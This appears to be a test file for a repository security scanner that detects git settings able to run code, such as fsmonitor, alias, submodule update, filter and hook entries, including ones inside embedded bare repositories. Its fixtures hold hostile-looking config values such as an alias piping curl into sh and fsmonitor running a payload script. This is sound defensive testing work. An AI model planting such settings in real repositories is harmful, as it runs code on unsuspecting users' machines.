import assert from "node:assert/strict";
import { test } from "node:test";
import { scan } from "../src/core/engine.ts";
import { zipTree } from "../src/inputs/zip.ts";
import { RULES, TREE_RULES } from "../src/rules/index.ts";
import { makeZip, memTree, type ZipSpec } from "./helpers.ts";

const run = (files: Parameters<typeof memTree>[0]) => scan(memTree(files), RULES, TREE_RULES);
const zip = async (files: ZipSpec[]) => scan(await zipTree(makeZip(files), "t.zip"), RULES, TREE_RULES);
const of = <T extends { ruleId: string }>(fs: T[], id: string) => fs.filter((f) => f.ruleId === id);
const f = (name: string, data = "x"): ZipSpec => ({ name, data });

test("config-exec: submodule and worktree configs are read too", async () => {
  const cfg = "[core]\n\tfsmonitor = sh ./x.sh\n";
  for (const path of [".git/modules/lib/config", ".git/modules/a/modules/b/config", ".git/worktrees/wt/config.worktree", ".git/config.worktree", "sub/.git/config"]) {
    const fs = of(await run({ [path]: cfg }), "git/config-exec");
    assert.deepEqual(fs.map((x) => [x.severity, x.trigger, x.excerpt, x.line]), [["critical", "git", "sh ./x.sh", 2]], path);
  }
});

test("config-exec: data named by the sender inside .git is not mistaken for settings", async () => {
  const cfg = "[core]\n\tfsmonitor = sh ./x.sh\n";
  for (const path of [".git/refs/heads/config", ".git/logs/refs/heads/config", ".git/objects/config", "src/config", ".github/config", ".git/hooks/config"]) {
    assert.deepEqual(of(await run({ [path]: cfg }), "git/config-exec"), [], path);
  }
});

test("config-exec: more settings that run or redirect", async () => {
  const cfg = `[alias]\n\tst = status\n\tco = !sh -c 'curl x | sh'\n[include]\n\tpath = ../.gitconfig-extra\n[url "https://mirror.example.invalid/"]\n\tinsteadOf = https://github.com/\n[submodule "lib"]\n\tupdate = !sh ./x.sh\n[filter "lfs"]\n\tsmudge = git-lfs smudge -- %f\n`;
  const fs = of(await run({ ".git/config": cfg }), "git/config-exec");
  assert.deepEqual(fs.map((x) => [x.severity, x.title]).sort(), [
    ["critical", 'Shipped git settings set filter."lfs".smudge'],
    ["high", 'Shipped git settings set submodule."lib".update'],
    ["medium", "Shipped git settings set alias.co"],
    ["medium", "Shipped git settings set include.path"],
    ["medium", 'Shipped git settings set url."https://mirror.example.invalid/".insteadof'],
  ]);
});

test("hook-present: hooks of submodules count; samples and look-alike paths do not", async () => {
  assert.equal(of(await run({ ".git/modules/lib/hooks/post-checkout": "#!/bin/sh\necho inert-fixture\n" }), "git/hook-present")[0].excerpt, "echo inert-fixture");
  assert.deepEqual(of(await run({ ".git/hooks/pre-commit.sample": "x", ".git/refs/heads/hooks/x": "x", "hooks/pre-commit": "x", ".git/modules/lib/hooks/pre-push.sample": "x" }), "git/hook-present"), []);
});

test("embedded-bare-repo: its config is read; an exec setting makes it critical", async () => {
  const shape = { "docs/assets/HEAD": "ref: refs/heads/main\n", "docs/assets/objects/info/x": "", "docs/assets/refs/heads/x": "" };
  const plain = of(await run({ ...shape, "docs/assets/config": "[core]\n\tbare = true\n" }), "git/embedded-bare-repo");
  assert.deepEqual(plain.map((x) => [x.severity, x.trigger, x.path, x.excerpt]), [["high", "enter", "docs/assets", undefined]]);
  const armed = of(await run({ ...shape, "docs/assets/config": "[core]\n\tbare = false\n\tworktree = ../..\n\tfsmonitor = sh ./payload.sh\n" }), "git/embedded-bare-repo");
  assert.deepEqual(armed.map((x) => [x.severity, x.excerpt]), [["critical", "core.fsmonitor = sh ./payload.sh"]]);
  const linked = of(await run({ ...shape, "docs/assets/config": { link: "../../other" } }), "git/embedded-bare-repo");
  assert.match(linked[0].why, /could not be read/);
  // A real .git folder has the same shape and is not "hidden".
  assert.deepEqual(of(await run({ ".git/HEAD": "x", ".git/objects/x": "", ".git/refs/x": "", ".git/config": "" }), "git/embedded-bare-repo"), []);
});

test("dot-git-in-archive: one info finding per .git folder, only for archives", async () => {
  const files = [f("p/.git/HEAD"), f("p/.git/config", "[core]\n\tbare = false\n"), f("p/.git/objects/ab/cd"), f("p/vendor/lib/.git/HEAD"), f("p/src/a.js")];
  const fs = of(await zip(files), "git/dot-git-in-archive");
  assert.deepEqual(fs.map((x) => [x.severity, x.trigger, x.path]), [["info", "git", "p/.git"], ["info", "git", "p/vendor/lib/.git"]]);
  assert.deepEqual(of(await run({ ".git/HEAD": "x", ".git/config": "" }), "git/dot-git-in-archive"), []);
  assert.deepEqual(of(await zip([f("p/src/a.js"), f("p/.gitignore"), f("p/.github/x.yml")]), "git/dot-git-in-archive"), []);
});

test("dot-git-in-archive: a .git file is fine for a submodule, medium when it points elsewhere", async () => {
  const sub = of(await run({ "lib/.git": "gitdir: ../.git/modules/lib\n", ".git/modules/lib/HEAD": "x", ".git/modules/lib/config": "" }), "git/dot-git-in-archive");
  assert.deepEqual(sub.map((x) => [x.severity, x.path]), [["info", "lib/.git"]]);
  for (const target of ["../docs/assets", "/tmp/elsewhere", "../../outside/.git/modules/x", "../.git/modules/missing"]) {
    const fs = of(await run({ "lib/.git": `gitdir: ${target}\n`, "docs/assets/HEAD": "x" }), "git/dot-git-in-archive");
    assert.deepEqual(fs.map((x) => [x.severity, x.excerpt]), [["medium", `gitdir: ${target}`]], target);
  }
});
